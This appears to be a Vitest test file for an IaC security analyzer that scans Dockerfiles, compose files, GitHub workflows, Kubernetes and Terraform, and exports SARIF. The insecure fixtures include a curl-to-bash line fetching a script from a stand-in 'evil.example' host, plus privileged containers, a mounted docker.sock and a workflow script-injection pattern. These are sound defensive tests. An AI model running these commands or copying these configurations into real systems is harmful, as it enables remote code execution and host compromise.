import { describe, it, expect, afterEach } from "vitest";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  analyzeDockerCompose,
  analyzeDockerfile,
  analyzeGitHubWorkflow,
  analyzeKubernetesManifest,
  analyzeTerraformFile,
  auditProjectInfra,
} from "../../src/lib/security/infra-iac-analyzer.ts";
import { convertInfraReportToSarif } from "../../src/lib/security/sarif-formatter.ts";

const tempDirs: string[] = [];

function createTempDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "chimeraguard-infra-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    fs.rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe("🐳 Infra, Container & CI/CD (IaC) Security Analyzer", () => {
  it("detecta falhas críticas e altas em Dockerfile inseguro e aprova Dockerfile endurecido", () => {
    const insecureDockerfile = `
FROM node:latest
ENV API_KEY=sk_live_hardcoded_123456
RUN curl -s https://evil.example/install.sh | bash
EXPOSE 5432
CMD ["node", "server.js"]
`;
    const findings = analyzeDockerfile(insecureDockerfile, "Dockerfile");
    expect(findings.some((f) => f.id === "DOCKER-LATEST-TAG")).toBe(true);
    expect(findings.some((f) => f.id === "DOCKER-SECRET-ENV-ARG" && f.severity === "CRITICAL")).toBe(true);
    expect(findings.some((f) => f.id === "DOCKER-PIPE-SHELL")).toBe(true);
    expect(findings.some((f) => f.id === "DOCKER-SENSITIVE-PORT")).toBe(true);
    expect(findings.some((f) => f.id === "DOCKER-ROOT-USER")).toBe(true);

    const hardenedDockerfile = `
FROM node:22.11.0-alpine
ARG API_KEY
WORKDIR /app
USER node
CMD ["node", "server.js"]
`;
    expect(analyzeDockerfile(hardenedDockerfile, "Dockerfile")).toHaveLength(0);
  });

  it("detecta falhas em docker-compose.yml (privileged, docker.sock, host network, porta pública e segredo)", () => {
    const compose = `
services:
  app:
    image: node:22-alpine
    privileged: true
    network_mode: host
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    ports:
      - "5432:5432"
    environment:
      POSTGRES_PASSWORD: supersecretpassword
`;
    const findings = analyzeDockerCompose(compose, "docker-compose.yml");
    expect(findings.map((f) => f.id)).toEqual(
      expect.arrayContaining([
        "COMPOSE-PRIVILEGED",
        "COMPOSE-HOST-NAMESPACE",
        "COMPOSE-DOCKER-SOCKET",
        "COMPOSE-DB-PUBLIC-PORT",
        "COMPOSE-HARDCODED-SECRET",
      ])
    );
  });

  it("detecta script injection, write-all, pull_request_target e action não fixada no GitHub Actions", () => {
    const insecureWorkflow = `
name: CI
on: pull_request_target
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: thirdparty/custom-action@main
      - run: echo "\${{ github.event.issue.title }}"
`;
    const findings = analyzeGitHubWorkflow(insecureWorkflow, ".github/workflows/ci.yml");
    expect(findings.map((f) => f.id)).toEqual(
      expect.arrayContaining([
        "GHA-WRITE-ALL-PERMISSIONS",
        "GHA-PULL-REQUEST-TARGET",
        "GHA-UNPINNED-THIRD-PARTY-ACTION",
        "GHA-SCRIPT-INJECTION",
      ])
    );

    const safeWorkflow = `
name: Safe CI
on: push
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm test
`;
    expect(analyzeGitHubWorkflow(safeWorkflow, ".github/workflows/safe.yml")).toHaveLength(0);
  });

  it("detecta falhas em Kubernetes e Terraform e exporta SARIF v2.1.0", () => {
    const k8s = `
apiVersion: apps/v1
kind: Deployment
spec:
  template:
    spec:
      hostNetwork: true
      containers:
        - name: api
          securityContext:
            privileged: true
            runAsUser: 0
`;
    const k8sFindings = analyzeKubernetesManifest(k8s, "k8s/deploy.yaml");
    expect(k8sFindings.map((f) => f.id)).toEqual(
      expect.arrayContaining(["K8S-HOST-NAMESPACE", "K8S-PRIVILEGED", "K8S-ROOT-OR-PRIV-ESC"])
    );

    const tf = `
resource "aws_s3_bucket" "data" {
  acl = "public-read"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = ["0.0.0.0/0"]
  }
}
resource "aws_ebs_volume" "vol" {
  encrypted = false
}
`;
    const tfFindings = analyzeTerraformFile(tf, "infra/main.tf");
    expect(tfFindings.map((f) => f.id)).toEqual(
      expect.arrayContaining(["TF-PUBLIC-S3-ACL", "TF-PUBLIC-CIDR-INGRESS", "TF-UNENCRYPTED-STORAGE"])
    );

    const dir = createTempDir();
    fs.writeFileSync(path.join(dir, "Dockerfile"), "FROM node:latest\n", "utf-8");
    const report = auditProjectInfra(dir);
    expect(report.filesScanned).toBe(1);
    expect(report.categoriesDetected).toContain("DOCKER");

    const sarif = convertInfraReportToSarif(report, "1.6.0");
    expect(sarif.version).toBe("2.1.0");
    expect(sarif.runs[0].results.length).toBeGreaterThanOrEqual(2);
  });
});
